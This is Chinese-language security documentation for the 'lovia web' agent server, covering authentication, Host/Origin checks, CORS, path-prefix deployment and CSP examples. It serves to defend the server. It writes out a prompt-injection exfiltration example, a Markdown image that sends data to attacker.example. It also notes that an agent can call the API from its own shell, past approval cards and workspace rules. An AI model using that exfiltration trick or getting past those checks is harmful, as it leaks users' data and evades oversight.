# 认证与安全

谁能访问托管的应用，以及交给别人用之前要检查什么。生产环境的运行方式（Worker、备份、反向代理的限制）见
[生产部署](deployment.md)。

> lovia web 的鉴权挡的是别的网站、别的机器，加上 token 后还挡同机的其他用户；它不隔离与你同一系统用户运行的程序，agent 自己的命令也在其中。要把 agent 和控制面隔开，用 Docker 或[远程工作区](workspace.md#远程工作区)。

## 挡住谁

| 对手 | 默认（回环地址、无 token） | `--token` / `LOVIA_WEB_TOKEN` | `auth=` |
| --- | --- | --- | --- |
| 别的机器 | 挡住：只绑定回环地址；绑定非回环地址又没有凭据时拒绝启动 | 挡住 | 由你决定 |
| 浏览器里的别的网站（DNS rebinding、跨站 POST） | 挡住：下面的 `Host` 和 `Origin` 检查 | 挡住：token 的 cookie 是 `SameSite=Strict` | 由你决定 |
| 同机的其他系统用户 | **不挡**：回环端口本机谁都能连 | 挡住。共享机器上请用环境变量 `LOVIA_WEB_TOKEN`，而不是 `--token`：命令行在 `ps` 里所有用户都看得到 | 由你决定 |
| 以你的身份运行的程序，含 agent 自己的 shell | **不挡** | **不挡**：它读得到命令行、`/proc/<pid>/environ` 和浏览器的 cookie | **不挡** |

审批卡片和[工作区模式](workspace.md#模式)是用来拦住 agent 误操作的产品功能，不是针对 agent 的安全边界：
一个铁了心的模型可以从自己的 shell 调用这个服务的 API，和你运行的任何程序一样。工作区底线不让 agent
的文件工具碰常见浏览器的配置目录和 lovia 自己的密钥，这提高了门槛，但和所有这类规则一样可以绕过。
要真正隔离，就让 agent 的命令跑在别处：Docker 里，或另一台机器上（[远程工作区](workspace.md#远程工作区)）。

## 认证

`serve()` 绑定回环地址时默认不要求凭据。绑定非回环地址时，直接传入的 Agent 会自动获得
一个生成的 token，启动时打印一次，同时给出可直接打开的 `/?token=...` UI 链接；
而既未设置 `token` 也未设置 `auth` 的应用会被拒绝运行。因此，通过 `serve()` 启动的业务
API 不会在非回环地址上匿名开放。

绑定回环地址且没有 token 时，API 只应答本机自己的地址：`Host` 不是 `localhost`、
回环地址或 `*.localhost` 的请求会得到 403（`local_origin_required`）。
这样，把域名指向 `127.0.0.1` 的网页（DNS rebinding）就无法发起运行或读取文件。

别的网站的页面它也不应答。网页能让浏览器发出不经 CORS 预检的请求——没有请求体的 POST（停止运行、
立即执行定时任务）、表单上传——而浏览器会在 `Origin` 头里写明是哪个页面。`Origin` 既不是本服务自己的地址
（主机和端口），也不是下面声明的名字或 [`cors_origins`](web-server.md#create_app-与-serve) 之一的请求，
同样在读取请求体之前得到 403。本机其他端口上的页面（`http://localhost:3000`）也在其中。`curl`、脚本和扩展的
`ctx.api` 不发送 `Origin`，不受影响。读取应答本来就做不到：服务不发送 CORS 响应头。别的网站也不能把页面
嵌进自己的框架里、诱导你点它的按钮（`Content-Security-Policy: frame-ancestors 'self'`）。

转发公网 `Host` 的反向代理（Caddy 默认如此，nginx 配了 `proxy_set_header Host $host`
时也是）要和这种网页区分开，只需声明它转发时用的名字——域名或 IP 都行，可重复：

```python
serve(app, allowed_hosts=["chat.example.com"])   # 或：lovia web --allowed-host chat.example.com
```

nginx 默认（转发上游自己的 `Host`）时也要声明：浏览器的 `Origin` 仍是公网名字，页面上的修改操作需要它。
这不是认证：凡是能以这个名字到达代理的人都能进来，所以登录要由代理来做。配了 `token`
或 `auth` 的应用完全不做这些检查。这些检查属于 `serve()`（以及 `lovia web`）：
你自己运行或挂载的无认证应用同样不受检查。

```python
serve(create_app(agent, token="s3cret"), host="0.0.0.0")   # 固定 token
serve(agent, host="0.0.0.0")                                # 自动生成并打印
```

token 会保护 lovia 的所有 API 路由。你自己加的路由用
`dependencies=[Depends(require_token("s3cret"))]`（`from lovia.web import require_token`）加上同样的检查。
`/healthz`、`/api/docs`、
`/api/openapi.json`、UI 页面和静态资源默认不要求认证。`lovia web` 自己构建的 app 还会在
`/health` 上应答健康检查（`--app` 传入的 app 按原样提供）。客户端可以通过以下方式提交 token：

- **普通 API 请求和聊天 SSE**：发送 `Authorization: Bearer <token>`。聊天流由
  `fetch` 读取，可以携带请求头。
- **内置 UI**：将 token 保存到 cookie。`/api/events` 使用 `EventSource`，无法自定义
  请求头，因此会通过 cookie 认证；`<img>` 预览和下载链接也使用同一 cookie。UI 可从
  `/?token=...` 链接读取 token，也会在收到 401 后提示输入。

如需基于会话的认证、OAuth 或用户级身份，可以传入任意 FastAPI 依赖来替换内置检查；
保护范围仍是同一组路由：

```python
async def my_auth(request: Request) -> None:
    if not valid(request):
        raise HTTPException(status_code=401)

serve(create_app(agent, auth=my_auth), host="0.0.0.0")
```

它保护的范围和 token 完全相同，由此带来四点影响：

- **内置 UI 需要 cookie。** `EventSource`、`<img>` 预览和下载链接都无法携带自定义请求头，
  只读取 `Authorization` 的依赖会把它们挡在外面，因此还要接受你的会话 cookie。
- **自己添加的路由需要自己保护。** 挂载时加上 `dependencies=[Depends(my_auth)]`。
  UI 页面和 `/api/docs` 仍然公开；如需保护整个站点，请使用中间件或反向代理。
- **它在读取请求体之前运行**，被拒绝的请求不会读取请求体。依赖需要请求体时（例如验签），
  请使用 `await request.body()`，不要用 `request.stream()` 或 `Body()` 参数。
  在[扩展](web-settings.md#扩展)的路由上它会运行两次：一次在读取请求体之前，一次作为这些路由自己的依赖。
- **跨域前端使用 cookie 认证时**，需要允许携带凭据的 CORS，而 `cors_origins` 不会开启这一项
  （见下文）。

跨域场景下，请不要设置 `cors_origins`，自行添加中间件：

```python
from fastapi.middleware.cors import CORSMiddleware

app = create_app(agent, auth=my_auth)
app.add_middleware(
    CORSMiddleware,
    allow_origins=["https://chat.example.com"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)
```

如果前后端属于不同的站点（而不只是同一站点的不同子域名），cookie 必须设为
`SameSite=None`，此时需要自行防范 CSRF：取消运行、立即执行定时任务、上传文件等接口是
无请求体或 multipart 的 POST，属于不触发 CORS 预检的“简单请求”。内置 token cookie 使用
`SameSite=Strict`，不受影响。

**登录跳转。** 内置页面无法显示你的登录表单，需要告诉它登录页在哪里。设置
`ui=ChatUI(login_url="/login?next={next}")` 后，只要 API 请求被你的依赖以 401 拒绝，浏览器
就会跳转到该地址，其中 `{next}` 会替换为当前页面经过 URL 编码的路径（含查询参数）。未设置
`login_url` 时，页面只提示用户未登录。短时间内多个 401 只会触发一次处理；内置 token 校验
返回的 401（错误码 `server_token`）仍然弹出 token 输入框。

**退出登录。** 页面把界面状态存在浏览器里——未发送的草稿和附件、面板布局、偏好设置——
所用的 `localStorage` 和 `sessionStorage` key 都以 `lovia-` 开头。浏览器可能多人共用时，
让你自己的退出登录在离开页面前清掉它们：

```js
for (const store of [localStorage, sessionStorage])
  for (const key of Object.keys(store)) if (key.startsWith('lovia-')) store.removeItem(key);
```

`create_app()` 本身默认不启用认证；交给其他 ASGI 服务器运行时，请自行传入 `token` 或
`auth`。`serve()` 只检查由 `create_app()` 构建的应用；你自己的应用（例如挂载了
lovia 应用的那个）沿用自身的中间件，按原样运行。

### 本机上的 lovia web

不带 token 的 `lovia web`、`lovia web --app`，以及回环地址上的 `serve(app)`，在
`http://127.0.0.1:5683` 应答任何浏览器，也应答不带凭据的脚本和 `curl`。什么都不问，什么都不存：
没有 cookie，也不配对。它做到的就是上表的前两行，仅此而已：你运行的每个程序也都能调用 API。

- **别人也在用的机器上**，设一个 token，并且用环境变量设：`LOVIA_WEB_TOKEN=… lovia web`。
  `--token` 在命令行上，机器上的每个用户都能在 `ps` 里看到。浏览器只问一次 token（或通过
  `/?token=…` 链接打开），存进 `SameSite=Strict` 的 cookie；脚本发送 `Authorization: Bearer <token>`。
- **在反向代理后面**又没有 token 时，写明人们打开的地址：`--allowed-host chat.example.com`（见上文）。
  登录由代理负责。
- **要让 agent 碰不到 API**，就让它的命令跑在 Docker 里或另一台机器上：token 和 `auth=` 都挡不住以你身份运行的程序。

## 部署在路径前缀下

反向代理把应用发布在 `/lovia/` 下、转发前剥掉该前缀时，需要把前缀告诉 uvicorn：

```nginx
location /lovia/ {
    proxy_pass http://127.0.0.1:5683/;   # 末尾的斜杠会剥掉 /lovia
}
```

```python
serve(app, root_path="/lovia")           # 或：lovia web --root-path /lovia
```

页面从每个请求中取得前缀，因此静态资源、API 请求、事件流和 token cookie 都限定在该前缀下；
同一主机上的两个实例各自保存 token，互不覆盖。静态资源地址不含协议和主机名，终止 TLS 的
代理也不会让它们变成被拦截的 `http://` 请求。服务端本身仍在根路径响应，请通过代理打开页面。

如果要把 `create_app()` 应用放进已有的 FastAPI 应用，可以直接挂载
（见 [HTTP API](http-api.md#挂载-create_app-应用)），前缀的处理方式相同。

## 安全检查

- 回环地址上不加认证的应用会应答本机上的每个程序（包括 Agent 的 shell）和每个用户：共享机器上请设
  `LOVIA_WEB_TOKEN`。token 和 `auth=` 都挡不住以服务所在用户身份运行的程序；要挡住它，让 Agent 的命令
  跑在 Docker 或远程工作区里。
- 个人使用时保持 `host="127.0.0.1"`。`serve()` 在非回环地址上从不匿名开放 API；
  请妥善保管 token，将其视同密码。
- 面向不可信用户时，应限制或关闭可写 Workspace。任何持有 token 的人都可以让 Agent
  修改文件或执行 Shell 命令。
- 设置 `suspend_after`，让无人处理的审批暂停运行，而不是长期占用容量。
- 只使用一个 Worker，并备份 SQLite 数据库。
- 多用户部署还需要 TLS、按用户认证（`auth=`）和限流。共享 token 只适合单用户场景。
- 审批卡片由正在聊天的人回答，所以面向别人提供服务时 `ask` 等于 `allow`：把工作区外的访问设成
  `deny`，密钥不要放在 agent 够得着的文件系统上（见[工作区](workspace.md#模式)）。
- 文件面板能读的就是对话模式不经询问能读的：`coding` 和 `trusted` 下包括根目录之外的文件（基线保护的凭据目录和
  `denied_paths` 除外），所以能用这个页面的人能在面板里打开它们，就像让 agent 去读一样。
- 不论哪种模式、`--home` 放在哪里，lovia 的 home 里有三样东西 agent 的文件工具碰不到：`config.json`（API 密钥）、
  哪些项目 MCP 服务已开启的记录，以及扩展目录（`extensions/`、`dev-extensions/`：lovia 以自己身份运行的代码，
  和存着扩展 token 的数据）。它们既不能读也不能写；链接到其中的 `AGENTS.md` 不会加载，指向扩展目录的技能也不会。
- 用 [`create_app(settings_dir=)`](web-server.md#模型在设置里配) 时，那个目录里的 `config.json` 以明文保存
  API 密钥，而且能用这个页面的人都能改模型配置。启动时只拒绝位于某个 Agent 本地工作区里的 `settings_dir`。
  工作区的基线只保护 `~/.lovia/config.*`，放在别处的这个文件和工作区外的其它文件没有区别：`coding`
  模式的文件工具不经询问就能读到它，Shell 命令能读到服务端账户能读的任何文件。让 `settings_dir`
  远离 Agent 工作的地方，把这个文件当作机密对待。
- 聊天页不设置 Content-Security-Policy，所以模板 block 和扩展脚本可以嵌入其他站点的 iframe。
  lovia 渲染的不可信内容（`html` 页面、文件面板的 HTML 预览）运行在自带防护的框架里：不透明源，
  也不能把自己导航到别处。你自己设置的页面策略（在反向代理或中间件里）会被这些 `srcdoc` 框架
  继承；页面依赖内联脚本，所以 `script-src` 必须允许内联；`frame-src` 不影响 `srcdoc` 框架。
  下文给出一个起步用的策略。

生产使用前请阅读完整的[生产部署](deployment.md)指南。

### Content-Security-Policy 示例

页面会渲染模型写的 Markdown，其中指向其他主机的图片在回复显示时就会被请求。如果模型读到了
不该外传的内容（网页或文件里的提示注入可以要求它这么做），它可以把这些数据放进图片 URL：
`![](https://attacker.example/?d=...)`，浏览器就会把它发出去。链接还需要用户点击，图片不需要。

能挡住这一点的最小策略是限制图片的来源。把它放在 `head` block 里：

```html+jinja
{% block head %}
<meta http-equiv="Content-Security-Policy" content="img-src 'self' data: blob:">
{% endblock %}
```

`data:` 是必需的：图表导出和样式表里的图标都用到它。lovia 自己的代码目前不显示 `blob:` 图片；
保留 `blob:` 是为了让扩展可以预览它手里的文件。`srcdoc` 框架会继承这条策略：`html` 页面本来就
只允许 `data:` 和 `blob:` 图片；文件面板的 HTML 预览里的图片现在也要过这条规则，用户依赖这个
预览的话请检查一下。

更严格的策略（带 `default-src`，写在同一个标签里，或由反向代理以响应头下发）必须继续允许页面
及其框架用到的东西：

```text
default-src 'self';
script-src 'self' 'unsafe-inline';
style-src 'self' 'unsafe-inline';
img-src 'self' data: blob:;
font-src 'self' data:;
media-src 'self' data: blob:;
connect-src 'self';
object-src 'self'
```

- 脚本的 `'unsafe-inline'`：页面顶部的主题脚本、包住每个不可信文档的框架里的转发脚本，以及
  `html` 页面自己的脚本。样式：这些框架里的 `<style>` 元素。
- `connect-src 'self'`：API 请求和 `/api/events` 事件流。
- `object-src 'self'`：PDF 预览是一个 `<embed>`。
- `font-src data:` 和 `media-src data: blob:`：`html` 页面自己的策略允许这些；不写的话，这类
  页面就用不了它们。
- Mermaid 和 ECharts 在首次使用时从应用的 `/static/` 加载，`'self'` 已经覆盖。不需要
  `'unsafe-eval'`。
- 加上 `ChatUI(scripts=, styles=)` 和模板 block 加载资源的来源。
- `frame-src` 不影响 `srcdoc` 框架；按你自己的 iframe 需要设置。

加上策略后看一下浏览器控制台里的 CSP 报错：你的扩展或视图可能还需要更多。

## 延伸阅读

- [生产部署](deployment.md)：生产环境运行服务端
- [Web 服务端](web-server.md)：`create_app()` 的选项，包括 `token` 和 `auth`
- [HTTP API](http-api.md#认证)：token 在请求里怎么传
